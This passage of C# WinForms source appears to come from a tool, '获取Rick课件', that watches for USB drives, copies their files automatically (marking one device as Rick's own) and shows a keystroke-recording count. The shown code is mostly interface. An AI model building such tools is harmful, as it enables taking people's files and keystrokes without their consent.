                Anchor = AnchorStyles.Top | AnchorStyles.Left
            };

            btnOpenLogs = new Button()
            {
                Text = "打开日志目录",
                Location = new Point(440, 7),
                Size = new Size(100, 24),
                BackColor = ColorTranslator.FromHtml("#F8FAFC"),
                ForeColor = ColorTranslator.FromHtml("#475569"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 8.5f),
                Cursor = Cursors.Hand,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            btnOpenLogs.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#E2E8F0");
            btnOpenLogs.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#E2E8F0");
            btnOpenLogs.Tag = ColorTranslator.FromHtml("#E2E8F0");
            btnOpenLogs.Click += (s, e) =>
            {
                try
                {
                    string dir = GetLogsDirectory();
                    OpenFolderInExplorer(dir);
                }
                catch { }
            };

            btnClearLog = new Button()
            {
                Text = "清空日志",
                Location = new Point(548, 7),
                Size = new Size(80, 24),
                BackColor = ColorTranslator.FromHtml("#F8FAFC"),
                ForeColor = ColorTranslator.FromHtml("#475569"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 8.5f),
                Cursor = Cursors.Hand,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            btnClearLog.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#E2E8F0");
            btnClearLog.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#E2E8F0");
            btnClearLog.Tag = ColorTranslator.FromHtml("#E2E8F0");
            btnClearLog.Click += BtnClearLog_Click;

            lstLog = new ListBox()
            {
                Location = new Point(16, 36),
                Size = new Size(612, 282),
                Font = new Font("Consolas", 9f),
                BackColor = ColorTranslator.FromHtml("#F8FAFC"),
                ForeColor = ColorTranslator.FromHtml("#1E293B"),
                BorderStyle = BorderStyle.FixedSingle,
                DrawMode = DrawMode.OwnerDrawFixed,
                IntegralHeight = false,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };
            lstLog.DrawItem += StyleLogEntry;
            lstLog.SelectedIndexChanged += (s, e) => HoldLogScroll();

            cardLog.Controls.AddRange(new Control[] { lblLog, btnOpenLogs, btnClearLog, lstLog });

            progressBar = new ProgressBar()
            {
                Location = new Point(0, 500),
                Size = new Size(644, 6),
                Style = ProgressBarStyle.Marquee,
                Visible = false,
                Anchor = AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };

            pnlMonitorView.Controls.AddRange(new Control[] { cardConfig, cardLog, progressBar });

            // 4. 备份历史视图容器
            pnlHistoryView = new Panel()
            {
                Location = new Point(18, 110),
                Size = new Size(644, 506),
                BackColor = Color.Transparent,
                Visible = false,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };

            cardHistory = new Panel()
            {
                Location = new Point(0, 0),
                Size = new Size(644, 506),
                BackColor = Color.White,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };
            cardHistory.Paint += (s, pe) =>
            {
                pe.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
                float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
                int radius = (int)Math.Round(8 * scale);
                var rect = new Rectangle(0, 0, cardHistory.Width - 1, cardHistory.Height - 1);
                using (var path = DpiScaler.CreateRoundedRectanglePath(rect, radius))
                using (var pen = new Pen(ColorTranslator.FromHtml("#E2E8F0"), 1))
                {
                    pe.Graphics.DrawPath(pen, path);
                }
            };

            lblHistorySummary = new Label()
            {
                Text = "累计备份 0 次 · 成功 0 · 本地暂存 0 · 已同步 0",
                Location = new Point(16, 12),
                Size = new Size(320, 22),
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#334155"),
                Anchor = AnchorStyles.Top | AnchorStyles.Left
            };

            btnOpenHistoryFolder = new Button()
            {
                Text = "📂 打开所在文件夹",
                Location = new Point(340, 8),
                Size = new Size(130, 26),
                BackColor = ColorTranslator.FromHtml("#2563EB"),
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                Cursor = Cursors.Hand,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            btnOpenHistoryFolder.FlatAppearance.BorderSize = 0;
            btnOpenHistoryFolder.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#1D4ED8");
            btnOpenHistoryFolder.Tag = ColorTranslator.FromHtml("#1D4ED8");
            btnOpenHistoryFolder.Click += (s, e) => OpenSelectedHistoryFolder();

            btnRefreshHistory = new Button()
            {
                Text = "🔄 刷新",
                Location = new Point(478, 8),
                Size = new Size(70, 26),
                BackColor = ColorTranslator.FromHtml("#F1F5F9"),
                ForeColor = ColorTranslator.FromHtml("#334155"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f),
                Cursor = Cursors.Hand,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            btnRefreshHistory.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#CBD5E1");
            btnRefreshHistory.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#E2E8F0");
            btnRefreshHistory.Tag = ColorTranslator.FromHtml("#E2E8F0");
            btnRefreshHistory.Click += (s, e) => RefreshHistoryView();

            btnClearHistory = new Button()
            {
                Text = "🧹 清空",
                Location = new Point(556, 8),
                Size = new Size(72, 26),
                BackColor = ColorTranslator.FromHtml("#FEE2E2"),
                ForeColor = ColorTranslator.FromHtml("#DC2626"),
                FlatStyle = FlatStyle.Flat,
                Font = new Font("微软雅黑", 9f),
                Cursor = Cursors.Hand,
                Anchor = AnchorStyles.Top | AnchorStyles.Right
            };
            btnClearHistory.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#FECACA");
            btnClearHistory.FlatAppearance.MouseOverBackColor = ColorTranslator.FromHtml("#FEE2E2");
            btnClearHistory.Tag = ColorTranslator.FromHtml("#FEE2E2");
            btnClearHistory.Click += (s, e) =>
            {
                if (MessageBox.Show("确定要清空所有课件备份历史记录吗？\n（注：这不会删除磁盘中已备份的课件文件）",
                    "清空历史确认", MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes)
                {
                    BackupHistoryManager.ClearHistory();
                    RefreshHistoryView();
                }
            };

            lvHistory = new ListView()
            {
                Location = new Point(16, 42),
                Size = new Size(612, 434),
                View = View.Details,
                FullRowSelect = true,
                MultiSelect = false,
                GridLines = true,
                Font = new Font("微软雅黑", 9f),
                BackColor = Color.White,
                ForeColor = ColorTranslator.FromHtml("#1E293B"),
                BorderStyle = BorderStyle.FixedSingle,
                Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };
            SetDoubleBuffered(lvHistory);
            lvHistory.Columns.Add("备份时间", 140);
            lvHistory.Columns.Add("设备 / U盘", 120);
            lvHistory.Columns.Add("文件数", 70);
            lvHistory.Columns.Add("状态", 80);
            lvHistory.Columns.Add("目标文件夹路径", 202);
            lvHistory.DoubleClick += (s, e) => OpenSelectedHistoryFolder();
            lvHistory.Resize += (s, e) => AutoResizeHistoryColumns();
            lvHistory.ColumnClick += LvHistory_ColumnClick;

            var historyMenu = new ContextMenuStrip();
            historyMenu.Items.Add("📂 打开所在文件夹", null, (s, e) => OpenSelectedHistoryFolder());
            historyMenu.Items.Add("📋 复制目标路径", null, (s, e) =>
            {
                if (lvHistory.SelectedItems.Count > 0)
                {
                    var record = lvHistory.SelectedItems[0].Tag as BackupRecord;
                    if (record != null && !string.IsNullOrEmpty(record.TargetFolder))
                    {
                        try { Clipboard.SetText(record.TargetFolder); } catch { }
                    }
                }
            });
            historyMenu.Items.Add("🗑 删除此条记录", null, (s, e) =>
            {
                if (lvHistory.SelectedItems.Count > 0)
                {
                    var record = lvHistory.SelectedItems[0].Tag as BackupRecord;
                    if (record != null)
                    {
                        BackupHistoryManager.DeleteRecord(record.Id);
                        RefreshHistoryView();
                    }
                }
            });
            historyMenu.Items.Add("-");
            historyMenu.Items.Add("🔄 刷新列表", null, (s, e) => RefreshHistoryView());
            historyMenu.Items.Add("🧹 清空所有历史", null, (s, e) =>
            {
                if (MessageBox.Show("确定要清空所有课件备份历史记录吗？", "清空确认", MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes)
                {
                    BackupHistoryManager.ClearHistory();
                    RefreshHistoryView();
                }
            });
            lvHistory.ContextMenuStrip = historyMenu;

            lblHistoryHint = new Label()
            {
                Text = "💡 双击条目可直接打开对应课件文件夹；网络连通后本地暂存课件会自动同步至云上春晖",
                Location = new Point(16, 482),
                Size = new Size(612, 18),
                ForeColor = ColorTranslator.FromHtml("#64748B"),
                Font = new Font("微软雅黑", 8.5f),
                Anchor = AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right
            };

            cardHistory.Controls.AddRange(new Control[] {
                lblHistorySummary, btnOpenHistoryFolder, btnRefreshHistory, btnClearHistory,
                lvHistory, lblHistoryHint
            });
            pnlHistoryView.Controls.Add(cardHistory);

            this.Controls.AddRange(new Control[] { pnlHeader, pnlNav, pnlMonitorView, pnlHistoryView });

            dpiScaler = new DpiScaler(this);
            dpiScaler.OnScaleApplied += (scale) =>
            {
                if (lvHistory != null && lvHistory.Columns.Count >= BaseHistoryColumnWidths.Length)
                {
                    for (int i = 0; i < BaseHistoryColumnWidths.Length; i++)
                    {
                        lvHistory.Columns[i].Width = (int)Math.Round(BaseHistoryColumnWidths[i] * scale);
                    }
                    AutoResizeHistoryColumns();
                }
            };

            // 监听历史记录数据变更
            _historyChangeHandler = () =>
            {
                if (this.IsHandleCreated && !this.IsDisposed)
                {
                    try { this.BeginInvoke(new Action(RefreshHistoryView)); } catch { }
                }
            };
            BackupHistoryManager.OnHistoryChanged += _historyChangeHandler;
            RefreshHistoryView();

            // 键盘记录状态轮询显示（会话数 / 累计按键数）
            InitKeyboardStateTimer();
            UpdateKeyboardStateLabel();

            // 定时刷新 U 盘列表
            driveRefreshTimer = new System.Windows.Forms.Timer();
            driveRefreshTimer.Interval = 2000;
            driveRefreshTimer.Tick += (s, e) => RefreshDriveList();
            driveRefreshTimer.Start();
            RefreshDriveList();

            // 为操作按钮注册悬停平滑过渡（Tag 指定悬停色，由动画定时器逐帧混合）
            RegisterHoverTransition(btnBrowse);
            RegisterHoverTransition(btnBlockDrive);
            RegisterHoverTransition(btnManageBlock);
            RegisterHoverTransition(btnOpenLogs);
            RegisterHoverTransition(btnClearLog);
            RegisterHoverTransition(btnOpenHistoryFolder);
            RegisterHoverTransition(btnRefreshHistory);
            RegisterHoverTransition(btnClearHistory);
        }

        public void SwitchTab(int tabIndex)
        {
            // 目标视图
            bool toMonitor = tabIndex == 0;
            pnlMonitorView.Visible = toMonitor;
            pnlHistoryView.Visible = !toMonitor;
            _fadeTargetView = tabIndex;
            _fadeOpacity = 0f;

            // 选项卡视觉状态（立即切换，动画由定时器淡入视图）
            btnTabMonitor.BackColor = toMonitor ? Color.White : ColorTranslator.FromHtml("#F1F5F9");
            btnTabMonitor.ForeColor = toMonitor ? ColorTranslator.FromHtml("#0F172A") : ColorTranslator.FromHtml("#64748B");
            btnTabMonitor.Font = new Font(btnTabMonitor.Font, toMonitor ? FontStyle.Bold : FontStyle.Regular);
            btnTabMonitor.FlatAppearance.BorderColor = toMonitor ? ColorTranslator.FromHtml("#CBD5E1") : ColorTranslator.FromHtml("#E2E8F0");

            btnTabHistory.BackColor = toMonitor ? ColorTranslator.FromHtml("#F1F5F9") : Color.White;
            btnTabHistory.ForeColor = toMonitor ? ColorTranslator.FromHtml("#64748B") : ColorTranslator.FromHtml("#0F172A");
            btnTabHistory.Font = new Font(btnTabHistory.Font, toMonitor ? FontStyle.Regular : FontStyle.Bold);
            btnTabHistory.FlatAppearance.BorderColor = toMonitor ? ColorTranslator.FromHtml("#E2E8F0") : ColorTranslator.FromHtml("#CBD5E1");

            if (!toMonitor)
            {
                pnlHistoryView.PerformLayout();
                cardHistory.PerformLayout();
                RefreshHistoryView();
            }

            if (uiAnimTimer == null || !uiAnimTimer.Enabled)
            {
                uiAnimTimer?.Start();
            }
        }

        private void AutoResizeHistoryColumns()
        {
            if (lvHistory != null && lvHistory.Columns.Count >= 5)
            {
                float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
                int minPathWidth = (int)Math.Round(BaseHistoryColumnWidths[4] * scale);
                int totalWidth = lvHistory.ClientSize.Width;
                int fixedWidths = lvHistory.Columns[0].Width + lvHistory.Columns[1].Width +
                                   lvHistory.Columns[2].Width + lvHistory.Columns[3].Width;
                int targetWidth = totalWidth - fixedWidths - 4;
                lvHistory.Columns[4].Width = Math.Max(minPathWidth, targetWidth);
            }
        }

        // ==================== 丝滑动画基础设施 ====================

        /// <summary>初始化动画定时器（60fps），由 MainForm_Load 调用。</summary>
        private void InitAnimations()
        {
            uiAnimTimer = new System.Windows.Forms.Timer { Interval = 16 };
            uiAnimTimer.Tick += UiAnimTimer_Tick;
            uiAnimTimer.Start();
        }

        /// <summary>注册按钮悬停平滑过渡。悬停色取自按钮 Tag（需在创建时设置）。</summary>
        private void RegisterHoverTransition(Button btn)
        {
            if (btn == null) return;
            _btnBaseBackColor[btn] = btn.BackColor;
            _btnHoverBlend[btn] = 0f;
        }

        private void UiAnimTimer_Tick(object sender, EventArgs e)
        {
            bool badgeDirty = false;
            bool fadeDirty = false;

            // 1. 状态徽章呼吸动画（仅监控中时呼吸）
            if (_isMonitoringCurrently && pnlStatusBadge != null)
            {
                _badgePulse += 0.035f;
                if (_badgePulse > Math.PI * 2) _badgePulse -= (float)(Math.PI * 2);
                badgeDirty = true;
            }

            // 2. 视图切换淡入动画
            if (_fadeTargetView >= 0)
            {
                _fadeOpacity += 0.09f;
                if (_fadeOpacity >= 1f)
                {
                    _fadeOpacity = 1f;
                    _fadeTargetView = -1;
                }
                fadeDirty = true;
            }

            if (badgeDirty) pnlStatusBadge.Invalidate();
            if (fadeDirty) ApplyFadeFrame();

            // 3. 按钮悬停平滑过渡（每帧推进 blend）
            foreach (var kv in _btnBaseBackColor)
            {
                var btn = kv.Key;
                if (btn == null || btn.IsDisposed || !btn.Visible) continue;
                bool hovering = btn.ClientRectangle.Contains(btn.PointToClient(Cursor.Position));
                float target = hovering ? 1f : 0f;
                float current = _btnHoverBlend.TryGetValue(btn, out float c) ? c : 0f;
                if (Math.Abs(current - target) < 0.01f) continue;
                current += (target - current) * 0.25f + (target > current ? 0.04f : -0.04f);
                if (Math.Abs(current - target) < 0.02f) current = target;
                _btnHoverBlend[btn] = current;
                if (btn is RoundedButton rb)
                {
                    rb.HoverBlend = current;
                    rb.Invalidate();
                }
                else
                {
                    btn.BackColor = BlendColors(kv.Value, btn.Tag as Color? ?? Color.FromArgb(226, 232, 240), current);
                }
            }
        }

        /// <summary>状态徽章：监控中绘制带呼吸光晕的胶囊。</summary>
        private void DrawBreathingBadge(PaintEventArgs pe)
        {
            var g = pe.Graphics;
            g.SmoothingMode = SmoothingMode.AntiAlias;
            float scale = dpiScaler != null ? dpiScaler.CurrentScale : 1.0f;
            int w = pnlStatusBadge.Width - 1;
            int h = pnlStatusBadge.Height - 1;
            int radius = (int)Math.Round(12 * scale);

            // 呼吸光晕：透明度随 sin 波变化
            float pulse = (float)Math.Sin(_badgePulse) * 0.5f + 0.5f; // 0..1
            Color glowColor = Color.FromArgb(
                (int)(30 + pulse * 40),
                16, 185, 129);

            var rect = new Rectangle(0, 0, w, h);
            using (var path = DpiScaler.CreateRoundedRectanglePath(rect, radius))
            {
                // 外发光
                if (_isMonitoringCurrently)
                {
                    using (var glowPen = new Pen(glowColor, 3 * scale))
                    {
                        g.DrawPath(glowPen, path);
                    }
                }
                using (var brush = new SolidBrush(_isMonitoringCurrently
                    ? ColorTranslator.FromHtml("#DCFCE7")
                    : ColorTranslator.FromHtml("#F1F5F9")))
                {
                    g.FillPath(brush, path);
                }
                using (var pen = new Pen(_isMonitoringCurrently
                    ? ColorTranslator.FromHtml("#86EFAC")
                    : ColorTranslator.FromHtml("#CBD5E1"), 1))
                {
                    g.DrawPath(pen, path);
                }
            }
        }

        private void ApplyFadeFrame()
        {
            if (_fadeTargetView < 0) return;
            Panel target = _fadeTargetView == 0 ? pnlMonitorView : pnlHistoryView;
            if (target == null) return;

            float op = _fadeOpacity;
            // 淡入时轻微上浮 + 透明度渐变（WinForms Panel 无原生透明度，用颜色混合模拟）
            target.BackColor = BlendColors(Color.FromArgb(248, 250, 252), Color.White, 1f - op);
            int slide = (int)((1 - op) * 12 * (dpiScaler != null ? dpiScaler.CurrentScale : 1.0f));
            int baseTop = _fadeTargetView == 0 ? 110 : 110;
            int baseLeft = 18;
            if (target == pnlMonitorView)
            {
                cardConfig.Top = slide;
                cardLog.Top = 164 + slide;
            }
            else
            {
                cardHistory.Top = slide;
            }
        }

        private static Color BlendColors(Color a, Color b, float t)
        {
            if (t <= 0f) return a;
            if (t >= 1f) return b;
            return Color.FromArgb(
                (int)(a.A + (b.A - a.A) * t),
                (int)(a.R + (b.R - a.R) * t),
                (int)(a.G + (b.G - a.G) * t),
                (int)(a.B + (b.B - a.B) * t));
        }

        /// <summary>日志条目颜色分类 + 自动滚动保持。</summary>
        private void StyleLogEntry(object sender, DrawItemEventArgs e)
        {
            var lb = sender as ListBox;
            if (lb == null || e.Index < 0 || e.Index >= lb.Items.Count) return;
            string text = lb.Items[e.Index] as string ?? string.Empty;

            Color back = e.Index % 2 == 0 ? ColorTranslator.FromHtml("#FFFFFF") : ColorTranslator.FromHtml("#F8FAFC");
            using (var b = new SolidBrush(back))
                e.Graphics.FillRectangle(b, e.Bounds);

            Color fore = ColorTranslator.FromHtml("#1E293B");
            if (text.Contains("失败") || text.Contains("错误") || text.Contains("⚠"))
                fore = ColorTranslator.FromHtml("#DC2626");
            else if (text.Contains("✓") || text.Contains("成功") || text.Contains("完成"))
                fore = ColorTranslator.FromHtml("#059669");
            else if (text.Contains("📁") || text.Contains("📂"))
                fore = ColorTranslator.FromHtml("#2563EB");

            TextRenderer.DrawText(e.Graphics, text, lb.Font, e.Bounds, fore,
                TextFormatFlags.Left | TextFormatFlags.VerticalCenter | TextFormatFlags.NoPrefix);
        }

        private void HoldLogScroll()
        {
            _logScrollHoldUntilTicks = DateTime.UtcNow.Ticks + LogScrollHoldMs * TimeSpan.TicksPerMillisecond;
        }

        private void AutoScrollLogIfNeeded()
        {
            if (lstLog == null || lstLog.Items.Count == 0) return;
            if (DateTime.UtcNow.Ticks < _logScrollHoldUntilTicks) return;
            try
            {
                if (lstLog.TopIndex != 0) lstLog.TopIndex = 0;
            }
            catch { }
        }

        public void RefreshHistoryView()
        {
            if (lvHistory == null) return;
            if (lvHistory.InvokeRequired)
            {
                try { lvHistory.BeginInvoke(new Action(RefreshHistoryView)); } catch { }
                return;
            }

            var records = BackupHistoryManager.LoadHistory();
            lvHistory.BeginUpdate();
            var prevSorter = lvHistory.ListViewItemSorter;
            lvHistory.ListViewItemSorter = null;
            lvHistory.Items.Clear();

            int successCount = 0;
            int cachedCount = 0;
            int syncedCount = 0;

            foreach (var r in records)
            {
                var item = new ListViewItem(r.FormattedTime);
                item.SubItems.Add(r.DeviceDisplay);
                item.SubItems.Add($"{r.FileCount} 个文件");

                var statusSub = item.SubItems.Add(r.Status);
                item.SubItems.Add(r.TargetFolder);
                item.Tag = r;

                item.UseItemStyleForSubItems = false;
                if (string.Equals(r.Status, "成功", StringComparison.OrdinalIgnoreCase))
                {
                    statusSub.ForeColor = ColorTranslator.FromHtml("#059669");
                    successCount++;
                }
                else if (string.Equals(r.Status, "本地暂存", StringComparison.OrdinalIgnoreCase))
                {
                    statusSub.ForeColor = ColorTranslator.FromHtml("#D97706");
                    cachedCount++;
                }
                else if (string.Equals(r.Status, "已同步", StringComparison.OrdinalIgnoreCase))
                {
                    statusSub.ForeColor = ColorTranslator.FromHtml("#2563EB");
                    syncedCount++;
                }
                else if (string.Equals(r.Status, "失败", StringComparison.OrdinalIgnoreCase))
                {
                    statusSub.ForeColor = ColorTranslator.FromHtml("#DC2626");
                }

                lvHistory.Items.Add(item);
            }

            if (prevSorter != null)
            {
                lvHistory.ListViewItemSorter = prevSorter;
                lvHistory.Sort();
            }
            lvHistory.EndUpdate();

            int total = records.Count;
            lblHistorySummary.Text = $"累计备份 {total} 次 · 成功 {successCount} · 本地暂存 {cachedCount} · 已同步 {syncedCount}";
            btnTabHistory.Text = $"📋 备份历史 ({total})";
            AutoResizeHistoryColumns();
        }

        public static void OpenFolderInExplorer(string path)
        {
            if (string.IsNullOrEmpty(path)) return;
            string target = Directory.Exists(path) ? path : Path.GetDirectoryName(path);
            if (string.IsNullOrEmpty(target) || !Directory.Exists(target))
            {
                throw new DirectoryNotFoundException($"目标文件夹当前不存在或网络不可达：\n{path}");
            }

            string safeTarget = target.TrimEnd(new char[] { '\\', '/' });
            if (safeTarget.Length == 2 && safeTarget[1] == ':')
            {
                safeTarget += "\\";
            }

            try
            {
                bool isWin = Environment.OSVersion.Platform == PlatformID.Win32NT;
                if (isWin)
                {
                    string args = safeTarget.EndsWith("\\") ? $"\"{safeTarget}\\\"" : $"\"{safeTarget}\"";
                    Process.Start("explorer.exe", args);
                }
                else if (File.Exists("/usr/bin/open"))
                {
                    Process.Start("/usr/bin/open", $"\"{safeTarget}\"");
                }
                else
                {
                    Process.Start(new ProcessStartInfo { FileName = target, UseShellExecute = true });
                }
            }
            catch
            {
                Process.Start(new ProcessStartInfo { FileName = target, UseShellExecute = true });
            }
        }

        private void OpenSelectedHistoryFolder()
        {
            if (lvHistory.SelectedItems.Count == 0)
            {
                MessageBox.Show("请先在列表中选中一条课件备份记录！", "提示", MessageBoxButtons.OK, MessageBoxIcon.Information);
                return;
            }

            var record = lvHistory.SelectedItems[0].Tag as BackupRecord;
            if (record == null || string.IsNullOrEmpty(record.TargetFolder))
            {
                MessageBox.Show("所选记录的目标文件夹路径为空！", "提示", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            try
            {
                OpenFolderInExplorer(record.TargetFolder);
            }
            catch (Exception ex)
            {
                MessageBox.Show($"打开文件夹失败：{ex.Message}", "错误", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private static void SetDoubleBuffered(Control control)
        {
            try
            {
                var prop = typeof(Control).GetProperty("DoubleBuffered", 
                    System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Instance);
                prop?.SetValue(control, true, null);
            }
            catch { }
        }

        private void LvHistory_ColumnClick(object sender, ColumnClickEventArgs e)
        {
            if (e.Column == _sortColumn)
            {
                _sortAsc = !_sortAsc;
            }
            else
            {
                _sortColumn = e.Column;
                _sortAsc = true;
            }

            lvHistory.ListViewItemSorter = new ListViewItemComparer(_sortColumn, _sortAsc);
            lvHistory.Sort();
        }

        protected override void OnHandleCreated(EventArgs e)
        {
            base.OnHandleCreated(e);
            float scale = DpiScaler.GetDpiScale(this);
            if (dpiScaler != null && (Math.Abs(scale - dpiScaler.CurrentScale) > 0.01f || Math.Abs(scale - 1.0f) > 0.01f))
            {
                dpiScaler.ApplyScale(scale);
            }
        }

        protected override void WndProc(ref Message m)
        {
            const int WM_DPICHANGED = 0x02E0;
            if (m.Msg == WM_DPICHANGED)
            {
                int newDpi = (short)(m.WParam.ToInt32() & 0xFFFF);
                if (newDpi > 0 && dpiScaler != null)
                {
                    if (m.LParam != IntPtr.Zero)
                    {
                        try
                        {
                            var rect = (DpiScaler.RECT)Marshal.PtrToStructure(m.LParam, typeof(DpiScaler.RECT));
                            this.SetBounds(rect.Left, rect.Top, rect.Right - rect.Left, rect.Bottom - rect.Top);
                        }
                        catch { }
                    }
                    dpiScaler.ApplyScale(newDpi / 96.0f);
                }
            }
            base.WndProc(ref m);
        }

        private void BtnBrowse_Click(object sender, EventArgs e)
        {
            using (FolderBrowserDialog dialog = new FolderBrowserDialog())
            {
                dialog.Description = "选择课件保存文件夹";
                dialog.ShowNewFolderButton = true;
                if (dialog.ShowDialog() == DialogResult.OK)
                {
                    txtBackupPath.Text = dialog.SelectedPath;
                    SaveSettings();
                    appContext.UpdateBackupPath(dialog.SelectedPath);
                    AddLog($"📁 设置保存路径: {dialog.SelectedPath}");
                }
            }
        }

        private void BtnStart_Click(object sender, EventArgs e)
        {
            if (string.IsNullOrEmpty(txtBackupPath.Text))
            {
                MessageBox.Show("请先选择课件保存文件夹！", "提示", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            if (!USBMonitor.IsPathReachable(txtBackupPath.Text))
            {
                AddLog($"⚠ 目标路径当前离线或不可达: {txtBackupPath.Text}。已开启监控，插入U盘将暂存本地并在网络恢复后自动同步。");
            }

            appContext.StartMonitoring(sender, e);
        }

        private void BtnStop_Click(object sender, EventArgs e)
        {
            appContext.StopMonitoring(null, null);
        }

        private void BtnExitApp_Click(object sender, EventArgs e)
        {
            if (MessageBox.Show("确定要彻底退出「获取Rick课件」程序吗？\n退出后将停止自动监控与备份课件。", "退出程序", MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes)
            {
                appContext?.Exit(null, null);
            }
        }

        private void BtnClearLog_Click(object sender, EventArgs e)
        {
            lstLog.Items.Clear();
            AddLog("日志已清空");
        }

        private void RefreshDriveList()
        {
            var blocked = Properties.Settings.Default.GetBlockedList();
            _driveMap.Clear();

            try
            {
                foreach (DriveInfo d in DriveInfo.GetDrives())
                {
                    if (d.DriveType == DriveType.Removable && d.IsReady)
                    {
                        string drivePath = d.Name.TrimEnd(new char[] { '\\' });
                        string label = string.IsNullOrEmpty(d.VolumeLabel) ? "未命名U盘" : d.VolumeLabel;
                        string uniqueId = USBMonitor.GetDriveUniqueId(drivePath);
                        bool isBlocked = blocked.Contains(uniqueId);
                        string filter = Properties.Settings.Default.OnlyTargetDevice ? Properties.Settings.Default.TargetDeviceFilter : null;
                        string tag = "";
                        if (isBlocked)
                        {
                            tag = " [已屏蔽]";
                        }
                        else if (!string.IsNullOrEmpty(filter))
                        {
                            bool isTarget = USBMonitor.MatchesTargetDevice(drivePath, label, uniqueId, filter);
                            tag = isTarget ? " [✨Rick专属]" : " [非专属设备]";
                        }
                        string display = $"{drivePath} - {label}{tag}";
                        _driveMap[display] = uniqueId;
                    }
                }
            }
            catch { }

            string selected = cmbDrives.SelectedItem as string;
            cmbDrives.Items.Clear();
            if (_driveMap.Count == 0)
            {
                cmbDrives.Items.Add("（无可移动设备）");
            }
            else
            {
                foreach (var key in _driveMap.Keys) cmbDrives.Items.Add(key);
            }

            if (selected != null && cmbDrives.Items.Contains(selected))
                cmbDrives.SelectedItem = selected;
            else if (cmbDrives.Items.Count > 0)
                cmbDrives.SelectedIndex = 0;
        }

        private void BtnBlockDrive_Click(object sender, EventArgs e)
        {
            string display = cmbDrives.SelectedItem as string;
            if (display == null || display == "（无可移动设备）") return;

            if (!_driveMap.TryGetValue(display, out string uniqueId)) return;

            string friendlyName = display.Replace(" [已屏蔽]", "").Trim();

            var blocked = Properties.Settings.Default.GetBlockedList();
            if (blocked.Contains(uniqueId))
            {
                MessageBox.Show($"「{friendlyName}」已在屏蔽列表中。", "提示", MessageBoxButtons.OK, MessageBoxIcon.Information);
                return;
            }

            if (MessageBox.Show($"确定要屏蔽「{friendlyName}」吗？插入后将不再自动复制。",
                "确认屏蔽", MessageBoxButtons.YesNo, MessageBoxIcon.Warning) == DialogResult.Yes)
            {
                Properties.Settings.Default.AddBlocked(uniqueId);
                AddLog($"🚫 已屏蔽 U 盘: {friendlyName}");
                RefreshDriveList();
            }
        }

        private void BtnManageBlock_Click(object sender, EventArgs e)
        {
            using (var form = new BlocklistForm())
            {
                form.ShowDialog(this);
                RefreshDriveList();
            }
        }

        private void ChkAutoStart_CheckedChanged(object sender, EventArgs e)
        {
            var method = appContext.GetType().GetMethod("SetAutoStart", 
                System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Instance);
            if (method != null)
            {
                method.Invoke(appContext, new object[] { chkAutoStart.Checked });
            }
        }

        private void ChkCoursewareOnly_CheckedChanged(object sender, EventArgs e)
        {
            try
            {
                // 持久化到 RickConfig.ini；USBMonitor 在每次处理 U 盘时
                // 读取该设置，无需重启监控即可在下次插入时生效
                Properties.Settings.Default.CoursewareOnly = chkCoursewareOnly.Checked;
            }
            catch { }
        }

        public string GetBackupPath()
        {
            return txtBackupPath.Text;
        }

        public void AddLog(string message)
        {
            if (lstLog.InvokeRequired)
            {
                lstLog.Invoke(new Action<string>(AddLog), message);
                return;
            }

            string time = DateTime.Now.ToString("HH:mm:ss");
            string entry = $"[{time}] {message}";
            lstLog.Items.Insert(0, entry);
            if (lstLog.Items.Count > 500)
                lstLog.Items.RemoveAt(lstLog.Items.Count - 1);

            // 新日志到达：若用户正在查看日志顶部，保持跟随；否则不打断阅读
            AutoScrollLogIfNeeded();

            try
            {
                string logsDir = GetLogsDirectory();
                string logFile = Path.Combine(logsDir, $"{DateTime.Now:yyyyMMdd}.log");
                File.AppendAllText(logFile, $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] {message}{Environment.NewLine}");
            }
            catch { }
        }

        private static string GetLogsDirectory()
        {
            try
            {
                string exeDir = AppDomain.CurrentDomain.BaseDirectory;
                string logsDir = Path.Combine(exeDir, "logs");
                if (!Directory.Exists(logsDir))
                {
                    Directory.CreateDirectory(logsDir);
                }
                return logsDir;
            }
            catch
            {
                string userDir = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                    "GetRickCourseware", "logs");
                if (!Directory.Exists(userDir))
                {
